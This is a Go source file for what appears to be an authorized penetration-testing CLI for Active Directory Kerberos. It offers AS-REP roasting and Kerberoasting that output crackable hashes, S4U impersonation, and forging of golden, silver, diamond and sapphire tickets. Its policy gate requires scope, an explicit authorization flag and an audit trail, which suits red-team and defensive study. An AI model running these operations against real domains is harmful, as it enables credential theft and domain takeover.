// Package kerbops implements the adioe-kerbops CLI: active Kerberos operations
// (TGT/TGS acquisition, AS-REP roasting, Kerberoasting). Every capability runs
// through the operate policy envelope (engagement workspace, scope, --authorized,
// hash-chained audit) and supports --dry-run for policy verification.
package kerbops

import (
	"encoding/hex"
	"flag"
	"fmt"
	"io"
	"os"
	"sort"
	"strconv"
	"strings"
	"time"

	"github.com/Ganron007/AD-IOE/internal/adapters/kerberos"
	"github.com/Ganron007/AD-IOE/internal/cli"
	"github.com/Ganron007/AD-IOE/internal/core/fsutil"
	"github.com/Ganron007/AD-IOE/internal/core/model"
	"github.com/Ganron007/AD-IOE/internal/core/policy"
	corews "github.com/Ganron007/AD-IOE/internal/core/workspace"
	"github.com/Ganron007/AD-IOE/internal/packs/operate/internal/oprun"
)

// Run executes the adioe-kerbops CLI.
func Run(args []string, stdout, stderr io.Writer) int {
	rest, ok := cli.PrepareGlobalArgs(args, stderr)
	if !ok {
		return cli.ExitUsage
	}
	args = rest
	if len(args) == 0 {
		usage(stderr)
		return cli.ExitUsage
	}
	switch args[0] {
	case "gettgt":
		return runGetTGT(args[1:], stdout, stderr)
	case "getst":
		return runGetST(args[1:], stdout, stderr)
	case "asreproast":
		return runASREPRoast(args[1:], stdout, stderr)
	case "kerberoast":
		return runKerberoast(args[1:], stdout, stderr)
	case "renew":
		return runRenew(args[1:], stdout, stderr)
	case "validate":
		return runValidate(args[1:], stdout, stderr)
	case "s4u2self":
		return runS4U2Self(args[1:], stdout, stderr)
	case "s4u2proxy":
		return runS4U2Proxy(args[1:], stdout, stderr)
	case "u2u":
		return runU2U(args[1:], stdout, stderr)
	case "forward":
		return runForward(args[1:], stdout, stderr)
	case "proxy":
		return runProxy(args[1:], stdout, stderr)
	case "unpac":
		return runUnPAC(args[1:], stdout, stderr)
	case "forge":
		return runForge(args[1:], stdout, stderr)
	case "version", "--version", "-v":
		fmt.Fprintf(stdout, "adioe-kerbops %s\n", cli.Version)
		return cli.ExitOK
	case "help", "-h", "--help":
		usage(stdout)
		return cli.ExitOK
	default:
		fmt.Fprintf(stderr, "unknown command %q\n\n", args[0])
		usage(stderr)
		return cli.ExitUsage
	}
}

func usage(w io.Writer) {
	fmt.Fprint(w, `adioe-kerbops — active Kerberos operations (operate; engagement workspace required)

Usage:
  adioe-kerbops gettgt   [flags]           Request a TGT (optional --out ccache)
  adioe-kerbops getst    [flags] --spn <spn>   Request a service ticket (optional --out ccache)
  adioe-kerbops asreproast [flags]         AS-REP roast a user without pre-auth
  adioe-kerbops kerberoast [flags] --spn <spn>  Kerberoast an SPN
  adioe-kerbops renew    [flags]           Renew a TGT (from ccache or credentials)
  adioe-kerbops validate [flags]           Validate a TGT with the KDC
  adioe-kerbops s4u2self  [flags] --impersonate <user>
  adioe-kerbops s4u2proxy [flags] --impersonate <user> --spn <target-spn>
  adioe-kerbops u2u       [flags] --target-user <user> --target-tgt <file> --out <ticket>
  adioe-kerbops forward   [flags] [--address <ip>]... --out <ticket>
  adioe-kerbops proxy     [flags] --spn <target-spn> [--address <ip>]... --out <ticket>
  adioe-kerbops unpac     [flags]
  adioe-kerbops forge golden|silver|diamond|sapphire [flags] --key <hex> --out <kirbi>
  adioe-kerbops version

Common flags:
  -w, --workspace <dir>   Engagement workspace (kind=engagement, profile=operate; required)
  --authorized            Required explicit authorization flag for operate capabilities
  --dry-run               Run the policy gate + audit record only; perform no network I/O
  --dc <host>             Domain controller / KDC host (required; must be in scope)
  --realm <REALM>         Kerberos realm (default: uppercased -d/--domain)
  -d, --domain <domain>   Domain / realm
  -u, --user <name>       Username
  -p, --password <pw>     Password
  -H, --hashes <LM:NT>    NT hash (NT part is used)
  --aes-key <hex>         128/256-bit AES key
  --keytab <file>         Keytab file
  --ccache <file>         Existing ccache (for getst)
  --out/-o <file>         Save resulting ticket/ccache
  --prefer-rc4            Prefer RC4 service tickets (kerberoast)
  --fast                  Use FAST Kerberos armoring
  --fast-armor-ccache <f> Use a separate TGT ccache as FAST armor
  --postdate <RFC3339>    Request a postdated TGT
  --no-pac                Request service tickets without a PAC (getst)
  --format hashcat|john   Hash output format for roast commands (default hashcat)
Exit codes: 0 ok, 1 error, 2 usage, 3 policy denied, 4 verification failed.
`)
}

func newFlagSet(name, usageLine string, stderr io.Writer) *flag.FlagSet {
	fs := flag.NewFlagSet(name, flag.ContinueOnError)
	fs.SetOutput(stderr)
	fs.Usage = func() { fmt.Fprintln(stderr, usageLine) }
	return fs
}

type commonFlags struct {
	auth       cli.AuthFlags
	wsDir      string
	realm      string
	out        string
	authorized bool
	dryRun     bool
	format     string
	preferRC4  bool
	spn        string
	confirmed  bool
	fast       bool
	fastArmor  string
	postdate   time.Time
	noPAC      bool
}

func registerCommon(fs *flag.FlagSet, c *commonFlags) {
	c.auth.Register(fs)
	fs.StringVar(&c.wsDir, "workspace", "", "engagement workspace directory")
	fs.StringVar(&c.wsDir, "w", "", "engagement workspace directory (alias)")
	fs.BoolVar(&c.authorized, "authorized", false, "explicit authorization for operate capability")
	fs.BoolVar(&c.dryRun, "dry-run", false, "policy gate + audit only, no network I/O")
	fs.StringVar(&c.realm, "realm", "", "Kerberos realm (default upper(domain))")
	fs.StringVar(&c.out, "out", "", "save ticket/ccache to file")
	fs.StringVar(&c.out, "o", "", "save ticket/ccache to file (alias)")
	fs.StringVar(&c.format, "format", "hashcat", "hash format for roast commands: hashcat or john")
	fs.BoolVar(&c.preferRC4, "prefer-rc4", false, "prefer RC4 service tickets")
	fs.BoolVar(&c.fast, "fast", false, "use FAST Kerberos armoring")
	fs.StringVar(&c.fastArmor, "fast-armor-ccache", "", "separate TGT ccache to use as FAST armor")
	fs.Func("postdate", "request a postdated TGT (RFC3339)", func(value string) error {
		t, err := time.Parse(time.RFC3339, strings.TrimSpace(value))
		if err != nil {
			return fmt.Errorf("invalid --postdate: %w", err)
		}
		c.postdate = t
		return nil
	})
	fs.BoolVar(&c.noPAC, "no-pac", false, "request service tickets without a PAC")
}

func (c *commonFlags) realmValue() string {
	if strings.TrimSpace(c.realm) != "" {
		return strings.ToUpper(strings.TrimSpace(c.realm))
	}
	return strings.ToUpper(strings.TrimSpace(c.auth.Domain))
}

func ntHashOnly(hashes string) string {
	h := strings.TrimSpace(hashes)
	if i := strings.LastIndex(h, ":"); i >= 0 {
		return strings.TrimSpace(h[i+1:])
	}
	return h
}

// newGate builds the policy gate used by kerbops; tests replace it with a fake
// resolver so default tests perform no DNS I/O.
var newGate = func() *policy.Gate { return &policy.Gate{} }

func authRealmKDCs(a cli.AuthFlags) map[string]string {
	if len(a.RealmKDCs) == 0 {
		return nil
	}
	out := make(map[string]string, len(a.RealmKDCs))
	for realm, kdc := range a.RealmKDCs {
		out[strings.ToUpper(strings.TrimSpace(realm))] = strings.TrimSpace(kdc)
	}
	return out
}

func kerberosTargets(c *commonFlags, primary ...string) []string {
	out := make([]string, 0, len(primary)+1+len(c.auth.RealmKDCs))
	seen := map[string]bool{}
	add := func(value string) {
		value = strings.TrimSpace(value)
		if value == "" {
			return
		}
		key := strings.ToLower(value)
		if seen[key] {
			return
		}
		seen[key] = true
		out = append(out, value)
	}
	for _, value := range primary {
		add(value)
	}
	add(c.auth.DC)
	realms := make([]string, 0, len(c.auth.RealmKDCs))
	for realm := range c.auth.RealmKDCs {
		realms = append(realms, realm)
	}
	sort.Strings(realms)
	for _, realm := range realms {
		add(c.auth.RealmKDCs[realm])
	}
	return out
}

func (c *commonFlags) clientOptions() kerberos.ClientOptions {
	return kerberos.ClientOptions{
		Username: c.auth.User, Realm: c.realmValue(), KDC: strings.TrimSpace(c.auth.DC),
		Password: c.auth.Password, NTHashHex: ntHashOnly(c.auth.Hashes), AESKeyHex: c.auth.AESKey,
		KeytabPath: c.auth.Keytab, CCachePath: c.auth.CCache, KirbiPath: c.auth.Kirbi, PreferRC4: c.preferRC4,
		PKINITCertPath: c.auth.PKINITCert, PKINITKeyPath: c.auth.PKINITKey,
		PKINITKDCCertPath: c.auth.PKINITKDCCert, PKINITAnchorPaths: []string(c.auth.PKINITCAs),
		PKINITInsecure: c.auth.PKINITInsecure, RealmKDCs: authRealmKDCs(c.auth),
		FAST: c.fast, FASTArmorCCache: c.fastArmor, Postdate: c.postdate, NoPAC: c.noPAC,
	}
}

// pinKDC applies policy-pinned home and cross-realm KDC IPs and a resolver
// limited to those pinned mappings (no unpinned DNS SRV lookups). It fails
// closed if any requested KDC endpoint is not present in the approval.
func pinKDC(opts *kerberos.ClientOptions, approved []policy.Endpoint, c *commonFlags) error {
	binding, err := policy.PinKerberosKDC(approved, strings.TrimSpace(c.auth.DC), authRealmKDCs(c.auth))
	if err != nil {
		return err
	}
	opts.KDC = binding.Home
	opts.RealmKDCs = binding.Realms
	opts.KDCResolver = kerberos.PinnedKDCResolver(opts.Realm, opts.KDC, opts.RealmKDCs)
	return nil
}

func capability(cmd, summary, risk string) policy.Capability {
	return policy.Capability{
		ID: "operate.kerbops." + cmd, Tool: "adioe-kerbops", Pillar: policy.PillarOperate,
		Summary: summary, Mutation: model.MutationWrite, TargetKinds: []string{"kdc"},
		RequiresEngagement: true, RequiresScope: true, Risk: risk,
	}
}

func (c *commonFlags) requireDC(stderr io.Writer) bool {
	if strings.TrimSpace(c.auth.DC) == "" {
		fmt.Fprintln(stderr, "error: --dc <host> is required")
		return false
	}
	return true
}

func runGetTGT(args []string, stdout, stderr io.Writer) int {
	fs := newFlagSet("gettgt", "usage: adioe-kerbops gettgt [flags] --dc <host> -w <workspace> --authorized", stderr)
	var c commonFlags
	registerCommon(fs, &c)
	if err := cli.ParseInterspersed(fs, args); err != nil {
		return cli.ExitUsage
	}
	if fs.NArg() != 0 {
		fmt.Fprintln(stderr, "error: unexpected positional arguments")
		return cli.ExitUsage
	}
	if !c.requireDC(stderr) {
		return cli.ExitUsage
	}
	if strings.TrimSpace(c.auth.CCache) != "" {
		fmt.Fprintln(stderr, "error: gettgt requests a new TGT and cannot be combined with --ccache")
		return cli.ExitUsage
	}
	if c.noPAC {
		fmt.Fprintln(stderr, "error: --no-pac is supported for service-ticket requests (getst), not gettgt")
		return cli.ExitUsage
	}
	opts := c.clientOptions()
	out := c.out
	return oprun.ExecutePinned(oprun.Spec{
		Capability:   capability("gettgt", "Request a Kerberos TGT", "medium"),
		WorkspaceDir: c.wsDir, Authorized: c.authorized, DryRun: c.dryRun, Gate: newGate(),
		Targets: kerberosTargets(&c, strings.TrimSpace(c.auth.DC)), Endpoints: policy.KerberosKDCEndpoints(strings.TrimSpace(c.auth.DC), authRealmKDCs(c.auth)), Args: args,
	}, stdout, stderr, func(w *corews.Workspace, approved []policy.Endpoint) (string, []string, error) {
		if err := pinKDC(&opts, approved, &c); err != nil {
			return "", nil, err
		}
		msg, err := kerberos.GetTGT(opts, out)
		if err != nil {
			return "", nil, err
		}
		if out != "" {
			vaultArtifacts, verr := saveKerbopsSecretFile(w, "kerbops/gettgt", out, stderr)
			if verr != nil {
				return "", nil, verr
			}
			return msg, append([]string{out}, vaultArtifacts...), nil
		}
		return msg, nil, nil
	})
}

func runGetST(args []string, stdout, stderr io.Writer) int {
	fs := newFlagSet("getst", "usage: adioe-kerbops getst [flags] --dc <host> --spn <spn> -w <workspace> --authorized", stderr)
	var c commonFlags
	registerCommon(fs, &c)
	if err := cli.ParseInterspersed(fs, args); err != nil {
		return cli.ExitUsage
	}
	if fs.NArg() != 0 {
		fmt.Fprintln(stderr, "error: unexpected positional arguments")
		return cli.ExitUsage
	}
	if !c.requireDC(stderr) {
		return cli.ExitUsage
	}
	if strings.TrimSpace(c.auth.SPN) == "" {
		fmt.Fprintln(stderr, "error: --spn is required")
		return cli.ExitUsage
	}
	opts := c.clientOptions()
	spn, out := c.auth.SPN, c.out
	return oprun.ExecutePinned(oprun.Spec{
		Capability:   capability("getst", "Request a Kerberos service ticket", "medium"),
		WorkspaceDir: c.wsDir, Authorized: c.authorized, DryRun: c.dryRun, Gate: newGate(),
		Targets: kerberosTargets(&c, strings.TrimSpace(c.auth.DC)), Endpoints: policy.KerberosKDCEndpoints(strings.TrimSpace(c.auth.DC), authRealmKDCs(c.auth)), Args: args,
	}, stdout, stderr, func(w *corews.Workspace, approved []policy.Endpoint) (string, []string, error) {
		if err := pinKDC(&opts, approved, &c); err != nil {
			return "", nil, err
		}
		msg, err := kerberos.GetST(opts, spn, out)
		if err != nil {
			return "", nil, err
		}
		if out != "" {
			vaultArtifacts, verr := saveKerbopsSecretFile(w, "kerbops/getst", out, stderr)
			if verr != nil {
				return "", nil, verr
			}
			return msg, append([]string{out}, vaultArtifacts...), nil
		}
		return msg, nil, nil
	})
}

func runRenew(args []string, stdout, stderr io.Writer) int {
	fs := newFlagSet("renew", "usage: adioe-kerbops renew [flags] --dc <host> -w <workspace> --authorized", stderr)
	var c commonFlags
	registerCommon(fs, &c)
	if err := cli.ParseInterspersed(fs, args); err != nil {
		return cli.ExitUsage
	}
	if fs.NArg() != 0 || !c.requireDC(stderr) {
		return cli.ExitUsage
	}
	opts := c.clientOptions()
	return oprun.ExecutePinned(oprun.Spec{
		Capability:   capability("renew", "Renew a Kerberos TGT", "medium"),
		WorkspaceDir: c.wsDir, Authorized: c.authorized, DryRun: c.dryRun, Gate: newGate(),
		Targets: kerberosTargets(&c, strings.TrimSpace(c.auth.DC)), Endpoints: policy.KerberosKDCEndpoints(strings.TrimSpace(c.auth.DC), authRealmKDCs(c.auth)), Args: args,
	}, stdout, stderr, func(w *corews.Workspace, approved []policy.Endpoint) (string, []string, error) {
		if err := pinKDC(&opts, approved, &c); err != nil {
			return "", nil, err
		}
		msg, err := kerberos.RenewTGT(opts)
		if err != nil {
			return "", nil, err
		}
		return msg, nil, nil
	})
}

func runValidate(args []string, stdout, stderr io.Writer) int {
	fs := newFlagSet("validate", "usage: adioe-kerbops validate [flags] --dc <host> -w <workspace> --authorized", stderr)
	var c commonFlags
	registerCommon(fs, &c)
	if err := cli.ParseInterspersed(fs, args); err != nil {
		return cli.ExitUsage
	}
	if fs.NArg() != 0 || !c.requireDC(stderr) {
		return cli.ExitUsage
	}
	opts := c.clientOptions()
	return oprun.ExecutePinned(oprun.Spec{
		Capability:   capability("validate", "Validate a Kerberos TGT", "low"),
		WorkspaceDir: c.wsDir, Authorized: c.authorized, DryRun: c.dryRun, Gate: newGate(),
		Targets: kerberosTargets(&c, strings.TrimSpace(c.auth.DC)), Endpoints: policy.KerberosKDCEndpoints(strings.TrimSpace(c.auth.DC), authRealmKDCs(c.auth)), Args: args,
	}, stdout, stderr, func(w *corews.Workspace, approved []policy.Endpoint) (string, []string, error) {
		if err := pinKDC(&opts, approved, &c); err != nil {
			return "", nil, err
		}
		msg, err := kerberos.ValidateTGT(opts)
		if err != nil {
			return "", nil, err
		}
		return msg, nil, nil
	})
}

func runS4U2Self(args []string, stdout, stderr io.Writer) int {
	fs := newFlagSet("s4u2self", "usage: adioe-kerbops s4u2self [flags] --impersonate <user> -o <kirbi>?", stderr)
	var c commonFlags
	registerCommon(fs, &c)
	imp := fs.String("impersonate", "", "user to impersonate")
	if err := cli.ParseInterspersed(fs, args); err != nil {
		return cli.ExitUsage
	}
	if fs.NArg() != 0 || !c.requireDC(stderr) || strings.TrimSpace(*imp) == "" {
		fmt.Fprintln(stderr, "error: --dc and --impersonate are required")
		return cli.ExitUsage
	}
	opts := c.clientOptions()
	user := *imp
	realm := c.realmValue()
	return oprun.ExecutePinned(oprun.Spec{
		Capability:   capability("s4u2self", "Request a service ticket on behalf of another user (S4U2Self)", "high"),
		WorkspaceDir: c.wsDir, Authorized: c.authorized, DryRun: c.dryRun, Gate: newGate(),
		Targets: kerberosTargets(&c, strings.TrimSpace(c.auth.DC)), Endpoints: policy.KerberosKDCEndpoints(strings.TrimSpace(c.auth.DC), authRealmKDCs(c.auth)), Args: args,
	}, stdout, stderr, func(w *corews.Workspace, approved []policy.Endpoint) (string, []string, error) {
		if err := pinKDC(&opts, approved, &c); err != nil {
			return "", nil, err
		}
		msg, raw, err := kerberos.S4U2SelfTicket(opts, user, realm)
		if err != nil {
			return "", nil, err
		}
		if strings.TrimSpace(c.out) != "" && len(raw) > 0 {
			if err := writeKirbiRaw(c.out, raw); err != nil {
				return "", nil, err
			}
		}
		vaultArtifacts, verr := saveKerbopsSecret(w, "kerbops/s4u2self", raw, stderr)
		if verr != nil {
			return "", nil, verr
		}
		return msg, vaultArtifacts, nil
	})
}

func runS4U2Proxy(args []string, stdout, stderr io.Writer) int {
	fs := newFlagSet("s4u2proxy", "usage: adioe-kerbops s4u2proxy [flags] --impersonate <user> --spn <target-spn>", stderr)
	var c commonFlags
	registerCommon(fs, &c)
	imp := fs.String("impersonate", "", "user to impersonate")
	if err := cli.ParseInterspersed(fs, args); err != nil {
		return cli.ExitUsage
	}
	if fs.NArg() != 0 || !c.requireDC(stderr) || strings.TrimSpace(*imp) == "" || strings.TrimSpace(c.auth.SPN) == "" {
		fmt.Fprintln(stderr, "error: --dc, --impersonate and --spn are required")
		return cli.ExitUsage
	}
	opts := c.clientOptions()
	user, spn, realm := *imp, c.auth.SPN, c.realmValue()
	return oprun.ExecutePinned(oprun.Spec{
		Capability:   capability("s4u2proxy", "Request a service ticket via S4U2Self + S4U2Proxy", "high"),
		WorkspaceDir: c.wsDir, Authorized: c.authorized, DryRun: c.dryRun, Gate: newGate(),
		Targets: kerberosTargets(&c, strings.TrimSpace(c.auth.DC)), Endpoints: policy.KerberosKDCEndpoints(strings.TrimSpace(c.auth.DC), authRealmKDCs(c.auth)), Args: args,
	}, stdout, stderr, func(w *corews.Workspace, approved []policy.Endpoint) (string, []string, error) {
		if err := pinKDC(&opts, approved, &c); err != nil {
			return "", nil, err
		}
		msg, raw, err := kerberos.S4U2ProxyTicket(opts, user, realm, spn)
		if err != nil {
			return "", nil, err
		}
		if strings.TrimSpace(c.out) != "" && len(raw) > 0 {
			if err := writeKirbiRaw(c.out, raw); err != nil {
				return "", nil, err
			}
		}
		vaultArtifacts, verr := saveKerbopsSecret(w, "kerbops/s4u2proxy", raw, stderr)
		if verr != nil {
			return "", nil, verr
		}
		return msg, vaultArtifacts, nil
	})
}

func runForge(args []string, stdout, stderr io.Writer) int {
	if len(args) == 0 {
		fmt.Fprintln(stderr, "usage: adioe-kerbops forge golden|silver|diamond|sapphire [flags]")
		return cli.ExitUsage
	}
	kind := strings.ToLower(args[0])
	switch kind {
	case "golden", "silver", "diamond", "sapphire":
	default:
		fmt.Fprintf(stderr, "error: unknown forge kind %q (valid: golden, silver, diamond, sapphire)\n", args[0])
		return cli.ExitUsage
	}
	fs := newFlagSet("forge "+kind, "usage: adioe-kerbops forge "+kind+" [flags] --key <hex> --out <kirbi>", stderr)
	var c commonFlags
	registerCommon(fs, &c)
	domainSID := fs.String("domain-sid", "", "account domain SID (golden/silver)")
	rid := fs.Uint("rid", 500, "user RID (golden/silver)")
	primaryGroupRID := fs.Uint("primary-group-rid", 513, "primary group RID (golden/silver)")
	keyHex := fs.String("key", "", "krbtgt or service account key (NT hash or AES key hex)")
	etype := fs.Int("etype", 0, "key encryption type (23=RC4, 17=AES128, 18=AES256)")
	logonDomain := fs.String("logon-domain", "", "NetBIOS domain name")
	logonServer := fs.String("logon-server", "", "NetBIOS DC name")
	var groupRIDs, extraSIDs cli.StringList
	fs.Var(&groupRIDs, "group-rid", "additional group RID (repeatable; golden/silver/diamond)")
	fs.Var(&extraSIDs, "extra-sid", "extra SID (repeatable; golden/silver/diamond)")
	oldPAC := fs.Bool("old-pac", false, "omit newer PAC hardening buffers")
	extraPAC := fs.Bool("extra-pac", false, "add UPN_DNS_INFO PAC buffer")
	extendedKDC := fs.Bool("extended-kdc-signature", false, "add extended KDC signature")
	kvno := fs.Int("kvno", 0, "key version number")
	userAccountControl := fs.Uint("user-account-control", 0, "PAC userAccountControl override")
	impersonate := fs.String("impersonate", "", "privileged user whose PAC to harvest (sapphire)")
	var start, end, renew time.Time
	fs.Func("start", "ticket start time (RFC3339)", func(v string) error { t, err := time.Parse(time.RFC3339, v); start = t; return err })
	fs.Func("end", "ticket end time (RFC3339)", func(v string) error { t, err := time.Parse(time.RFC3339, v); end = t; return err })
	fs.Func("renew-till", "ticket renew-till (RFC3339)", func(v string) error { t, err := time.Parse(time.RFC3339, v); renew = t; return err })
	if err := cli.ParseInterspersed(fs, args[1:]); err != nil {
		return cli.ExitUsage
	}
	if fs.NArg() != 0 {
		fmt.Fprintln(stderr, "error: unexpected positional arguments")
		return cli.ExitUsage
	}
	realm := c.realmValue()
	if strings.TrimSpace(c.auth.User) == "" || realm == "" || strings.TrimSpace(*keyHex) == "" || strings.TrimSpace(c.out) == "" {
		fmt.Fprintln(stderr, "error: -u/--user, realm (-d/--domain or --realm), --key and --out are required")
		return cli.ExitUsage
	}
	if (kind == "golden" || kind == "silver") && strings.TrimSpace(*domainSID) == "" {
		fmt.Fprintln(stderr, "error: --domain-sid is required for golden/silver tickets")
		return cli.ExitUsage
	}
	keyValue := strings.TrimSpace(*keyHex)
	if i := strings.LastIndex(keyValue, ":"); i >= 0 {
		keyValue = strings.TrimSpace(keyValue[i+1:])
	}
	keyBytes, keyErr := hex.DecodeString(keyValue)
	if keyErr != nil || (len(keyBytes) != 16 && len(keyBytes) != 32) {
		fmt.Fprintln(stderr, "error: --key must be a 16-byte NT hash or 16/32-byte AES key in hex")
		return cli.ExitUsage
	}
	if kind == "silver" && strings.TrimSpace(c.auth.SPN) == "" {
		fmt.Fprintln(stderr, "error: --spn is required for a silver ticket")
		return cli.ExitUsage
	}
	if kind == "sapphire" && strings.TrimSpace(*impersonate) == "" {
		fmt.Fprintln(stderr, "error: --impersonate is required for a sapphire ticket")
		return cli.ExitUsage
	}
	groups, err := parseUint32List([]string(groupRIDs))
	if err != nil {
		fmt.Fprintf(stderr, "error: %v\n", err)
		return cli.ExitUsage
	}
	target := strings.TrimSpace(c.auth.DC)
	if target == "" {
		target = realm
	}
	fopts := kerberos.ForgeOptions{
		Realm: realm, Username: c.auth.User, DomainSID: *domainSID, UserRID: uint32(*rid),
		PrimaryGroupRID: uint32(*primaryGroupRID), GroupRIDs: groups, ExtraSIDs: []string(extraSIDs),
		LogonDomainName: *logonDomain, LogonServer: *logonServer, KeyHex: *keyHex, KeyEType: *etype,
		SPN: c.auth.SPN, OutKirbi: c.out, OldPAC: *oldPAC, ExtraPAC: *extraPAC,
		ExtendedKDCSignature: *extendedKDC, KvNo: *kvno, UserAccountControl: uint32(*userAccountControl),
		StartTime: start, EndTime: end, RenewTill: renew,
	}
	opts := c.clientOptions()
	return oprun.ExecutePinned(oprun.Spec{
		Capability:   capability("forge."+kind, "Forge a "+kind+" Kerberos ticket", "high"),
		WorkspaceDir: c.wsDir, Authorized: c.authorized, DryRun: c.dryRun, Gate: newGate(),
		Targets: kerberosTargets(&c, target), Endpoints: policy.KerberosKDCEndpoints(strings.TrimSpace(c.auth.DC), authRealmKDCs(c.auth)), Args: args,
	}, stdout, stderr, func(w *corews.Workspace, approved []policy.Endpoint) (string, []string, error) {
		if err := pinKDC(&opts, approved, &c); err != nil {
			return "", nil, err
		}
		var (
			msg string
			err error
		)
		switch kind {
		case "golden":
			msg, err = kerberos.ForgeGoldenTicket(fopts)
		case "silver":
			msg, err = kerberos.ForgeSilverTicket(fopts)
		case "diamond":
			msg, err = kerberos.ForgeDiamondTicket(opts, *keyHex, kerberos.DiamondModifications{
				AddGroupRIDs: groups, ExtraSIDs: []string(extraSIDs), UserRID: uint32(*rid), PrimaryGroupRID: uint32(*primaryGroupRID),
			}, c.out)
		case "sapphire":
			msg, err = kerberos.ForgeSapphireTicket(opts, *keyHex, *etype, *impersonate, c.out)
		}
		if err != nil {
			return "", nil, err
		}
		vaultArtifacts, verr := saveKerbopsSecretFile(w, "kerbops/forge."+kind, c.out, stderr)
		if verr != nil {
			return "", nil, verr
		}
		return msg, append([]string{c.out}, vaultArtifacts...), nil
	})
}

func parseUint32List(values []string) ([]uint32, error) {
	var out []uint32
	for _, value := range values {
		for _, part := range strings.Split(value, ",") {
			part = strings.TrimSpace(part)
			if part == "" {
				continue
			}
			n, err := strconv.ParseUint(part, 10, 32)
			if err != nil {
				return nil, fmt.Errorf("invalid RID %q", part)
			}
			out = append(out, uint32(n))
		}
	}
	return out, nil
}

func writeKirbiRaw(path string, ticketRaw []byte) error {
	// S4U2Self raw ticket is a Ticket (APPLICATION[1]); store it as-is for
	// tooling that consumes a service ticket.
	return fsutil.WriteFileAtomic0600(path, ticketRaw)
}

// saveKerbopsSecret saves secret bytes into the workspace vault when
// --save-secrets is active.
func saveKerbopsSecret(w *corews.Workspace, key string, data []byte, stderr io.Writer) ([]string, error) {
	if !cli.ActiveGlobal().SaveSecrets {
		return nil, nil
	}
	if w == nil {
		return nil, fmt.Errorf("vault: workspace is required")
	}
	path, err := cli.SaveVaultSecrets(w, map[string][]byte{key: data}, stderr)
	if err != nil {
		return nil, fmt.Errorf("vault: %w", err)
	}
	return []string{path}, nil
}

func saveKerbopsSecretFile(w *corews.Workspace, key, path string, stderr io.Writer) ([]string, error) {
	if !cli.ActiveGlobal().SaveSecrets || strings.TrimSpace(path) == "" {
		return nil, nil
	}
	raw, err := os.ReadFile(path)
	if err != nil {
		return nil, fmt.Errorf("vault: read %s: %w", path, err)
	}
	return saveKerbopsSecret(w, key, raw, stderr)
}

func runASREPRoast(args []string, stdout, stderr io.Writer) int {
	fs := newFlagSet("asreproast", "usage: adioe-kerbops asreproast [flags] --dc <host> -w <workspace> --authorized", stderr)
	var c commonFlags
	registerCommon(fs, &c)
	if err := cli.ParseInterspersed(fs, args); err != nil {
		return cli.ExitUsage
	}
	if fs.NArg() != 0 {
		fmt.Fprintln(stderr, "error: unexpected positional arguments")
		return cli.ExitUsage
	}
	if !c.requireDC(stderr) {
		return cli.ExitUsage
	}
	if strings.TrimSpace(c.auth.User) == "" || c.realmValue() == "" {
		fmt.Fprintln(stderr, "error: -u/--user and realm (-d/--domain or --realm) are required")
		return cli.ExitUsage
	}
	user, realm, kdc, format := c.auth.User, c.realmValue(), strings.TrimSpace(c.auth.DC), c.format
	return oprun.ExecutePinned(oprun.Spec{
		Capability:   capability("asreproast", "AS-REP roast a user without Kerberos pre-authentication", "high"),
		WorkspaceDir: c.wsDir, Authorized: c.authorized, DryRun: c.dryRun, Gate: newGate(),
		Targets: kerberosTargets(&c, kdc), Endpoints: policy.KerberosKDCEndpoints(strings.TrimSpace(c.auth.DC), authRealmKDCs(c.auth)), Args: args,
	}, stdout, stderr, func(w *corews.Workspace, approved []policy.Endpoint) (string, []string, error) {
		pinned, ok := policy.FirstApprovedEndpoint(approved, kdc, 88)
		if !ok {
			return "", nil, fmt.Errorf("policy allowed target but returned no pinned KDC endpoint")
		}
		kdc = pinned.DialHost()
		hash, err := kerberos.ASREPRoast(user, realm, kdc, format)
		if err != nil {
			return "", nil, err
		}
		fmt.Fprintln(stdout, hash)
		vaultArtifacts, verr := saveKerbopsSecret(w, "kerbops/asreproast", []byte(hash+"\n"), stderr)
		if verr != nil {
			return "", nil, verr
		}
		return fmt.Sprintf("AS-REP roast completed for %s (hash printed to stdout)", user), vaultArtifacts, nil
	})
}

func runKerberoast(args []string, stdout, stderr io.Writer) int {
	fs := newFlagSet("kerberoast", "usage: adioe-kerbops kerberoast [flags] --dc <host> --spn <spn> -w <workspace> --authorized", stderr)
	var c commonFlags
	registerCommon(fs, &c)
	if err := cli.ParseInterspersed(fs, args); err != nil {
		return cli.ExitUsage
	}
	if fs.NArg() != 0 {
		fmt.Fprintln(stderr, "error: unexpected positional arguments")
		return cli.ExitUsage
	}
	if !c.requireDC(stderr) {
		return cli.ExitUsage
	}
	if strings.TrimSpace(c.auth.SPN) == "" {
		fmt.Fprintln(stderr, "error: --spn is required")
		return cli.ExitUsage
	}
	opts := c.clientOptions()
	spn, format := c.auth.SPN, c.format
	return oprun.ExecutePinned(oprun.Spec{
		Capability:   capability("kerberoast", "Kerberoast a service principal name", "high"),
		WorkspaceDir: c.wsDir, Authorized: c.authorized, DryRun: c.dryRun, Gate: newGate(),
		Targets: kerberosTargets(&c, strings.TrimSpace(c.auth.DC)), Endpoints: policy.KerberosKDCEndpoints(strings.TrimSpace(c.auth.DC), authRealmKDCs(c.auth)), Args: args,
	}, stdout, stderr, func(w *corews.Workspace, approved []policy.Endpoint) (string, []string, error) {
		if err := pinKDC(&opts, approved, &c); err != nil {
			return "", nil, err
		}
		hash, err := kerberos.Kerberoast(opts, spn, format)
		if err != nil {
			return "", nil, err
		}
		fmt.Fprintln(stdout, hash)
		vaultArtifacts, verr := saveKerbopsSecret(w, "kerbops/kerberoast", []byte(hash+"\n"), stderr)
		if verr != nil {
			return "", nil, verr
		}
		return fmt.Sprintf("Kerberoast completed for %s (hash printed to stdout)", spn), vaultArtifacts, nil
	})
}
